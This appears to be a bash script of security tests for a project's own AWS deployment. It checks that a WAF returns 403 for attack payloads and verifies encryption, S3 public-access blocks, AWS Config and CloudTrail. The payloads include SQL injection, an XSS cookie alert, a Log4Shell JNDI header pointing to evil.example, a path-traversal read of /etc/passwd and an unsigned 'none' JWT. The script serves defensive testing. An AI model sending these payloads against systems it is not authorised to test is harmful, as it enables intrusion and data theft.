#!/bin/bash
export AWS_PAGER=""
# SATC security tests (Deliverable 5 B2) - only against our own stack, within AWS penetration-testing policy.
set -uo pipefail
out() { aws cloudformation describe-stacks --stack-name "$1" --query "Stacks[0].Outputs[?OutputKey=='$2'].OutputValue" --output text; }
CF="https://$(out satc-app CloudFrontDomain)"
PASS=0; FAIL=0
expect() { local name=$1 want=$2; shift 2; local got; got=$(curl -s -o /dev/null -w '%{http_code}' "$@");
  if [ "$got" = "$want" ]; then echo "  PASS  $name -> $got"; PASS=$((PASS+1)); else echo "  FAIL  $name -> $got (expected $want)"; FAIL=$((FAIL+1)); fi; }

echo "== WAF: injection and OWASP Top 10 =="
expect "SQL injection in query string"      403 "$CF/app/products?id=1%27%20OR%20%271%27=%271"
expect "SQL injection UNION SELECT"         403 "$CF/app/orders?q=1%20UNION%20SELECT%20username,password%20FROM%20users--"
expect "SQL injection in JSON body (API)"   403 -X POST "$CF/api/orders" -H 'Content-Type: application/json' -d "{\"product_id\":\"POT-001' OR 1=1--\",\"centre_id\":\"BW-GAB\",\"qty\":1}"
expect "Cross-site scripting in query"      403 "$CF/app/products?search=%3Cscript%3Ealert(document.cookie)%3C/script%3E"
expect "Log4Shell / known bad input"        403 -H 'X-Api-Version: ${jndi:ldap://evil.example/a}' "$CF/app/health"
expect "Path traversal (LFI)"               403 "$CF/app/health?file=../../../../etc/passwd"
expect "Normal request still allowed"       200 "$CF/app/health"

echo "== Authentication bypass attempts =="
expect "No token"                            401 -X POST "$CF/api/orders" -H 'Content-Type: application/json' -d '{"product_id":"POT-001","centre_id":"BW-GAB","qty":1}'
expect "Forged / malformed JWT"              401 -X POST "$CF/api/orders" -H 'Authorization: eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.' -H 'Content-Type: application/json' -d '{"product_id":"POT-001","centre_id":"BW-GAB","qty":1}'
expect "Bypass CloudFront/WAF by calling ALB directly" 403 "http://$(out satc-app AlbDnsName)/app/health"

echo "== Encryption at rest =="
aws rds describe-db-instances --query 'DBInstances[].[DBInstanceIdentifier,StorageEncrypted,KmsKeyId]' --output table
aws dynamodb describe-table --table-name satc-inventory --query 'Table.SSEDescription' --output table
aws sqs get-queue-attributes --queue-url "$(aws sqs get-queue-url --queue-name satc-orders --query QueueUrl --output text)" --attribute-names KmsMasterKeyId --output table
for b in $(aws s3api list-buckets --query "Buckets[?starts_with(Name,'satc-')].Name" --output text); do
  printf "  %-40s %s\n" "$b" "$(aws s3api get-bucket-encryption --bucket "$b" --query 'ServerSideEncryptionConfiguration.Rules[0].ApplyServerSideEncryptionByDefault.SSEAlgorithm' --output text)"
done
aws ec2 describe-volumes --filters Name=tag:Name,Values=satc-app-root --query 'Volumes[].[VolumeId,Encrypted,VolumeType,Iops]' --output table

echo "== S3 public access =="
for b in $(aws s3api list-buckets --query "Buckets[?starts_with(Name,'satc-')].Name" --output text); do
  printf "  %-40s %s\n" "$b" "$(aws s3api get-public-access-block --bucket "$b" --query 'PublicAccessBlockConfiguration.[BlockPublicAcls,BlockPublicPolicy,IgnorePublicAcls,RestrictPublicBuckets]' --output text)"
done

echo "== AWS Config compliance =="
aws configservice describe-compliance-by-config-rule --query 'ComplianceByConfigRules[].[ConfigRuleName,Compliance.ComplianceType]' --output table

echo "== CloudTrail (last 10 management events) =="
aws cloudtrail lookup-events --max-results 10 --query 'Events[].[EventTime,EventName,Username]' --output table
aws cloudtrail get-trail-status --name satc-audit-trail --query '{Logging:IsLogging,LatestDelivery:LatestDeliveryTime}' --output table

echo; echo "RESULT: $PASS passed, $FAIL failed"
